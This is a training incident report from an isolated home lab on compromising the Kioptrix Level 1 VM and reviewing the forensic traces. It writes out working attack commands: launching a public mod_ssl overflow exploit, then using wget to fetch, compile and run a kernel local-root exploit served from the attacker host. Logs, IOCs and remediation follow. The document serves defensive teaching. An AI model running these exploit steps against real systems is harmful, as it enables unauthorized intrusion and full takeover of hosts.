# Incident Report: Kioptrix Level 1 — Web Service Compromise to Root

**Analyst:** Patrice Stebner  
**Date of exercise:** 2026-12-30 (~16:00 MST, America/Phoenix)  
**Environment:** Home DFIR lab, VirtualBox host-only network `192.168.56.0/24` (isolated, no internet access to the target)  
**Classification:** Training exercise / self-authorized. Target is a deliberately vulnerable VM (VulnHub Kioptrix Level 1) owned by the analyst.

---

## 1. Summary

A single host running an end-of-life Linux web stack was compromised from unauthenticated network access to full `root` control in two stages: a remote exploit of a vulnerable `mod_ssl` service for initial access, followed by a local kernel exploit for privilege escalation. This report documents the attack path and, more importantly, the forensic artifacts the activity left behind — and did **not** leave behind — on the victim.

| | |
|---|---|
| **Target host** | `192.168.56.101` (hostname `kioptrix`) |
| **Target OS** | Red Hat Linux 7.2 |
| **Attacker host** | `192.168.56.102` (Kali Linux) |
| **Initial access** | Apache `mod_ssl` 2.8.4 buffer overflow (CVE-2002-0082) |
| **Privilege escalation** | Linux kernel `ptrace`/kmod local root (CVE-2003-0127) |
| **Final privilege** | `uid=0(root)` |

---

## 2. Reconnaissance

Service/version scan from the attacker host:

```
sudo nmap -sV 192.168.56.101
```

**Open ports:**

| Port | Service | Notes |
|---|---|---|
| 22/tcp | SSH (OpenSSH) | Not the chosen path |
| 80/tcp | HTTP — Apache 1.3.20 (Unix) mod_ssl/2.8.4 OpenSSL/0.9.6b | Default Apache test page |
| 111/tcp | rpcbind | RPC portmapper |
| 139/tcp | Samba (netbios-ssn) 2.2.x | |
| 443/tcp | HTTPS — same Apache/mod_ssl stack | **Exploited service** |
| 32768/tcp | RPC (status) | |

The banner on port 443 was confirmed with:

```
curl -I http://192.168.56.101
```

```
Server: Apache/1.3.20 (Unix) (Red-Hat/Linux) mod_ssl/2.8.4 OpenSSL/0.9.6b
```

`mod_ssl/2.8.4` is below the 2.8.7 fix line -> vulnerable.

---

## 3. Enumeration

**SMB (anonymous):**

```
smbclient -L //192.168.56.101 -N
```

- **Finding:** Anonymous (null-session) SMB login succeeded.
- Workgroup: `MYGROUP`; shares limited to defaults (`IPC$`, `ADMIN$`).
- `searchsploit samba 2.2` showed known remote overflows for this Samba line (noted as an alternate path; not used in this run).

**Vulnerability lookup for the web service:**

```
searchsploit mod_ssl 2.8
```

Match: *Apache mod_ssl < 2.8.7 OpenSSL — 'OpenFuckV2.c' Remote Buffer Overflow* (Exploit-DB **47080**).

---

## 4. Initial Access — mod_ssl overflow (CVE-2002-0082)

The exploit was mirrored and compiled on the attacker host:

```
searchsploit -m 47080
gcc -o OpenFuck 47080.c -lcrypto      # OpenSSL 3.x deprecation warnings only; builds fine
```

Launched against the target (RedHat 7.2 / Apache 1.3.20 target ID `0x6b`, 40 parallel connections):

```
./OpenFuck 0x6b 192.168.56.101 443 -c 40
```

Result: a remote shell as the **web server user**:

```
bash-2.05$ id
uid=48(apache) gid=48(apache) groups=48(apache)
```

The exploit's built-in auto-escalation step failed because it tries to download its second-stage payload (`ptrace-kmod.c`) from a URL that no longer exists (`dl.packetstormsecurity.net` -> *Host not found*). Escalation was therefore performed manually.

---

## 5. Privilege Escalation — ptrace/kmod local root (CVE-2003-0127)

The second-stage source was served from the attacker host and pulled onto the victim:

```
# Attacker (Kali):
searchsploit -m 3
cp 3.c ptrace-kmod.c && python3 -m http.server 80

# Victim (apache shell):
cd /tmp
wget http://192.168.56.102/ptrace-kmod.c
gcc -o exploit ptrace-kmod.c -B /usr/bin
./exploit
```

Exploit output:

```
[+] Attached to 6133
[+] Signal caught
[+] Shellcode placed at 0x4001189d
[+] Now wait for suid shell ...
```

Result:

```
# id
uid=0(root) ...
```

Full control of the host achieved.

---

## 6. Forensic Artifacts (post-incident review)

Logs were examined **from the victim** as they would be in a real investigation.

### 6.1 `/var/log/httpd/error_log` — initial access is LOUD here

- A burst of near-simultaneous entries at `23:06:31`:
  ```
  [error] mod_ssl: SSL handshake timed out (client 192.168.56.102, server 127.0.0.1:443)
  ```
  The ~40 entries correspond directly to the `-c 40` connection flood. **Source IP `192.168.56.102` = the attacker.**
- Exploit signature line:
  ```
  [error] OpenSSL: error:1406908F:SSL routines:GET_CLIENT_FINISHED:connection id is different
  ```
  This string is a recognized indicator of compromise (IOC) for the mod_ssl overflow.
- Crashing Apache children (the overflow corrupting worker processes):
  ```
  [notice] child pid 6053 exit signal ... (14)
  Alarm clock
  ```

### 6.2 `last` — initial access is SILENT here

```
wtmp begins Wed Dec 30 22:27:53 2026
```

No interactive login was recorded. Because the foothold ran as the `apache` service account over the web service (not an SSH/console login), it never touched `wtmp`. **An investigator looking only at login logs would miss the intrusion entirely.**

### 6.3 `/var/log/messages` — privilege escalation trace

```
Dec 30 23:09:06 kioptrix kernel: request_module[net-pf-14]: waitpid(6133, ...) failed, errno 1
```

- Kernel-level evidence of the `ptrace`/kmod exploit.
- **PID 6133 matches** the `[+] Attached to 6133` line from the exploit output — a direct, correlatable link between attacker tooling and a victim-side artifact.

---

## 7. Analyst Takeaways

1. **Correlate multiple sources.** The attack was unmistakable in the web server logs yet invisible in the authentication logs. Relying on any single log would have produced a false "nothing happened" conclusion.
2. **Normalize timestamps first.** The victim's logs are stamped `23:06`, but the activity occurred ~16:06 MST. The target's clock runs in a different time zone, so an accurate timeline requires converting all evidence to one reference zone before correlation. Clock skew between evidence sources is a common and costly mistake in casework.
3. **Service-account footholds hide from login-centric monitoring.** Detection for this class of attack belongs at the web/application tier (crash loops, malformed-TLS IOCs), not just `wtmp`/`lastlog`.

---

## 8. Remediation (for a real host)

- Patch or retire `mod_ssl`/OpenSSL (the whole stack here is 20+ years EOL).
- Patch the kernel to remove the `ptrace`/kmod local-root path.
- Disable anonymous SMB (null sessions) and unneeded RPC services.
- Centralize and time-sync logs (NTP + remote syslog) so timestamps are trustworthy and tamper-resistant.

---

## 9. Indicators of Compromise (IOCs)

- Source IP `192.168.56.102` generating a rapid burst of `mod_ssl: SSL handshake timed out` errors.
- `OpenSSL: error:1406908F ... GET_CLIENT_FINISHED:connection id is different` in Apache `error_log`.
- Apache child processes exiting on `signal ... (14)` (SIGALRM) / `Alarm clock`.
- `request_module[net-pf-14]: waitpid(<pid>, ...) failed` in `/var/log/messages`.

---

*Exercise conducted in an isolated lab for training. Tools, targets, and techniques stay inside the host-only network.*
